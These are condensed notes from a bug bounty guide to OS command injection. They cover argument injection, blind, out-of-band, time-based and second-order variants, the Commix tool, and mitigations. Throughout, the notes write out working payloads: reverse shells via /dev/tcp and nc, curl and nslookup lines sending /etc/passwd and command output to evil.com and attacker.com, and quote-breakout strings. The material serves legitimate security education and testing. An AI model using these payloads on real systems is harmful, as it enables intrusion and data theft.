# YesWeHack - The ultimate Bug Bounty guide to OS command injection (Brumens, 2026-04-14)
Source: https://www.yeswehack.com/learn-bug-bounty/ultimate-guide-os-command-injection
Scraped: 2026-11-29 | CWE-78

## What it is
Untrusted input interpreted as an OS command. Classic surface: router dashboard `ping` check rendering output. Vulnerable Python: `os.popen("ping -c 4 '"+userInput+"'")`. Payload `127.0.0.1' && ls -an / # -` -> `ping -c 4 '127.0.0.1' && ls -an / # -'` (break out of single quote, `&&`, injected cmd, `#` comments the rest).

## OS command injection (CWE-77) vs argument injection (CWE-88)
- OS command injection: inject an ENTIRELY NEW system command. `$payload="; id"; system("find dummyfolder -name ".$payload)`.
- Argument injection: MODIFY an existing command's behavior by injecting extra ARGUMENTS. `$payload="dummy.txt -exec id ;"; system("find dummyfolder -name ".escapeshellcmd($payload))` - escapeshellcmd blocks new commands but NOT new arguments. Correct fix = escapeshellarg (constrains to one argument). KEY distinction: escapeshellcmd stops command injection but allows argument injection; escapeshellarg stops both.

## Impact
RCE with app privileges -> full app control, data access, lateral movement to internal machines. Real: CVE-2019-25224 (WordPress Database Backup plugin via mysqldump, unauth RCE, 70k+ installs).

## Classic / direct
Output returned to attacker. `user_input="dummyfile';id;x='"` -> `cat '/uploads/dummyfile';id;x='.pdf'`. stdout (incl. injected cmd) returned.

## Blind (no stdout returned)
`$path="x; id"; shell_exec("ls -an ".$path)` - can't see id output but still exploitable: reverse shell `sh -i >& /dev/tcp/1.2.3.3/1337 0>&1`.

## Common breakout patterns
`'; <cmd> # -` / `"; <cmd>; "` / `$(<cmd>)` / `` `<cmd>` `` / `||<cmd>||` / `&<cmd> # -` / `|<cmd> # -`.

## Out-of-band (OOB)
Force an external connection (curl/nslookup/ping/wget) to attacker server. `curl "$(uname).attacker.com:9999"`. Why OOB over time/reverse-shell: you often can't tell WHERE the payload triggers (web app, a spawned subprocess, async background, or another internal service). OOB confirms execution AND hints where it ran.
Example (ffmpeg convert): `video_input='x.mp4; curl "$(uname).attacker.com:9999" # x'` -> `ffmpeg -i x.mp4; curl "$(uname)..." # x output.gif`.
Exfil: DNS `nslookup "\`id | xxd -p\`.evil.com"` (hex-encode output into subdomain); HTTP `curl http://evil.com/ -X POST -d "$(cat /etc/passwd)"`.
OOB is especially valuable when the injected command runs in a background process / separate service (direct + time-based give false negatives there).

## Time-based (detection)
Response-timing difference. `sleep 7`, or `curl --connect-timeout 10 1:0`, or `ping -c 10 0`. ~7s delay = likely vulnerable. CAVEAT: server may send the HTTP response before the command finishes (async) -> impact shows as missing/incomplete data, not delay. So don't rely on time alone; complement with OOB. Use when outbound filtering blocks OOB pingbacks.
Example (Ruby dig): `result = \`dig #{domain} +noall +answer 2>&1\``; payload `example.com && sleep 7; # -`. Exploit by redirecting stdout to webroot: `example.com && id > /var/www/app/public/stdout.txt; # -` then `curl http://example.com/stdout.txt`. Or reverse shell.
Walkthrough (ImageMagick convert): `/saved/myphoto.png?size=120x120` -> `convert '<hex>.tmp.png' -resize '120x120' <hex>.png`. filename hex-encoded (hard to inject) but `size` inserted directly -> payload `'; id > /var/www/html/public/stdout.txt # -`.

## Second-order (stored)
Input stored first, executed later when reused in a system command. Email during registration containing a payload, executed later by a notification/maintenance/admin task. Detection: supply `attacker+$(whoami|{xxd,-p})@example.com`; trigger a feature that reuses the stored email (password reset, newsletter); received alias reveals hex-encoded output (`attacker+7777772d64617461@...`). `uname` to fingerprint OS (email received = Unix). Exploit: reverse shell with no spaces `attacker+$({nc,-c,sh,1.2.3.4,9999})@example.com`.

## Tooling
Commix (Anastasios Stasinopoulos): detects classic/blind/time-based/OOB; injection points GET/POST/headers/cookies/multipart; fingerprints OS, auto-finds payloads, spawns pseudo-shell. Caveat: verify manually first (premature automated payloads trip rate limits/WAFs). Detection should favor lighter targeted scans; Commix excels at exploitation.

## Mitigation
Validate input strictly (allowlist chars/formats/values); avoid building commands manually (safe APIs separating command from arguments); whitelists not blacklists; least privilege. Avoid shell execution; if required, safe argument handling + strict validation + least privilege.
